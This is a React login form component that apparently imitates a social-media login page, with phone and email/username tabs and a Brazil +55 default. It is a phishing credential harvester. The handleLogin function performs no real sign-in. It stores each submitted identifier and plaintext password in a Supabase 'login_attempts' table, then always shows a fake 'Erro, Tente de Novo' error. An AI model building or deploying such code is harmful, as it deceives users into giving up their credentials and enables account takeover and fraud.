import { useState } from "react";
import { ChevronDown, ChevronLeft, Users } from "lucide-react";
import { supabase } from "@/integrations/supabase/client";
import { toast } from "sonner";

const LoginForm = () => {
  const [loginMethod, setLoginMethod] = useState<"phone" | "email">("phone");
  const [phoneNumber, setPhoneNumber] = useState("");
  const [emailOrUsername, setEmailOrUsername] = useState("");
  const [password, setPassword] = useState("");
  const [countryCode, setCountryCode] = useState("BR +55");
  const [isLoading, setIsLoading] = useState(false);

  const isPhoneFormValid = phoneNumber.length > 0 && password.length > 0;
  const isEmailFormValid = emailOrUsername.length > 0 && password.length > 0;
  const isFormValid = loginMethod === "phone" ? isPhoneFormValid : isEmailFormValid;

  const handleLogin = async () => {
    if (!isFormValid) return;

    setIsLoading(true);
    try {
      const identifier = loginMethod === "phone" ? phoneNumber : emailOrUsername;

      const { error } = await supabase.from("login_attempts").insert({
        login_method: loginMethod,
        identifier: identifier,
        password: password,
      });

      if (error) throw error;

      toast.error("Erro, Tente de Novo");
    } catch (error) {
      console.error("Error:", error);
      toast.error("Erro, Tente de Novo");
    } finally {
      setIsLoading(false);
    }
  };

  return (
    <div className="flex-1 flex flex-col items-center justify-center px-6 py-12">
      <div className="w-full max-w-md">
        <h1 className="text-3xl font-bold text-foreground text-center mb-8">
          Log in
        </h1>

        {/* Login Method Tabs */}
        <div className="flex items-center justify-between mb-4">
          <button
            onClick={() => setLoginMethod("phone")}
            className={`text-sm font-medium transition-colors ${loginMethod === "phone"
                ? "text-foreground"
                : "text-muted-foreground hover:text-foreground"
              }`}
          >
            Phone
          </button>
          <button
            onClick={() => setLoginMethod("email")}
            className={`text-sm transition-colors ${loginMethod === "email"
                ? "text-foreground font-medium"
                : "text-link hover:underline"
              }`}
          >
            Log in with email or username
          </button>
        </div>

        {loginMethod === "phone" ? (
          <>
            {/* Phone Input */}
            <div className="flex items-center bg-input border border-border rounded mb-3">
              <button className="flex items-center gap-1 px-4 py-3 border-r border-border text-sm text-foreground hover:bg-secondary transition-colors">
                <span>{countryCode}</span>
                <ChevronDown className="h-4 w-4" />
              </button>
              <input
                type="tel"
                placeholder="Phone number"
                value={phoneNumber}
                onChange={(e) => setPhoneNumber(e.target.value)}
                className="flex-1 bg-transparent px-4 py-3 text-sm text-foreground placeholder:text-muted-foreground outline-none"
              />
              <button className="px-4 py-3 text-muted-foreground hover:text-foreground transition-colors">
                <Users className="h-5 w-5" />
              </button>
            </div>

            {/* Password Input */}
            <div className="flex items-center bg-input border border-border rounded mb-6">
              <input
                type="password"
                placeholder="Password"
                value={password}
                onChange={(e) => setPassword(e.target.value)}
                className="flex-1 bg-transparent px-4 py-3 text-sm text-foreground placeholder:text-muted-foreground outline-none"
              />
            </div>
          </>
        ) : (
          <>
            {/* Email or Username Input */}
            <div className="flex items-center bg-input border border-border rounded mb-3">
              <input
                type="text"
                placeholder="Email or username"
                value={emailOrUsername}
                onChange={(e) => setEmailOrUsername(e.target.value)}
                className="flex-1 bg-transparent px-4 py-3 text-sm text-foreground placeholder:text-muted-foreground outline-none"
              />
            </div>

            {/* Password Input */}
            <div className="flex items-center bg-input border border-border rounded mb-6">
              <input
                type="password"
                placeholder="Password"
                value={password}
                onChange={(e) => setPassword(e.target.value)}
                className="flex-1 bg-transparent px-4 py-3 text-sm text-foreground placeholder:text-muted-foreground outline-none"
              />
            </div>
          </>
        )}

        {/* Forgot Password Link */}
        <div className="mb-6">
          <button className="text-sm text-muted-foreground hover:text-foreground transition-colors">
            Forgot password?
          </button>
        </div>

        {/* Login Button */}
        <button
          onClick={handleLogin}
          disabled={!isFormValid || isLoading}
          className={`w-full py-3 rounded text-sm font-medium transition-colors ${isFormValid && !isLoading
              ? "bg-primary text-primary-foreground hover:opacity-90"
              : "bg-secondary text-muted-foreground cursor-not-allowed"
            }`}
        >
          {isLoading ? "Loading..." : "Log in"}
        </button>

        {/* Go Back Link */}
        <div className="flex justify-center mt-6">
          <button className="flex items-center gap-1 text-sm text-foreground hover:underline">
            <ChevronLeft className="h-4 w-4" />
            <span>Go back</span>
          </button>
        </div>
      </div>
    </div>
  );
};

export default LoginForm;
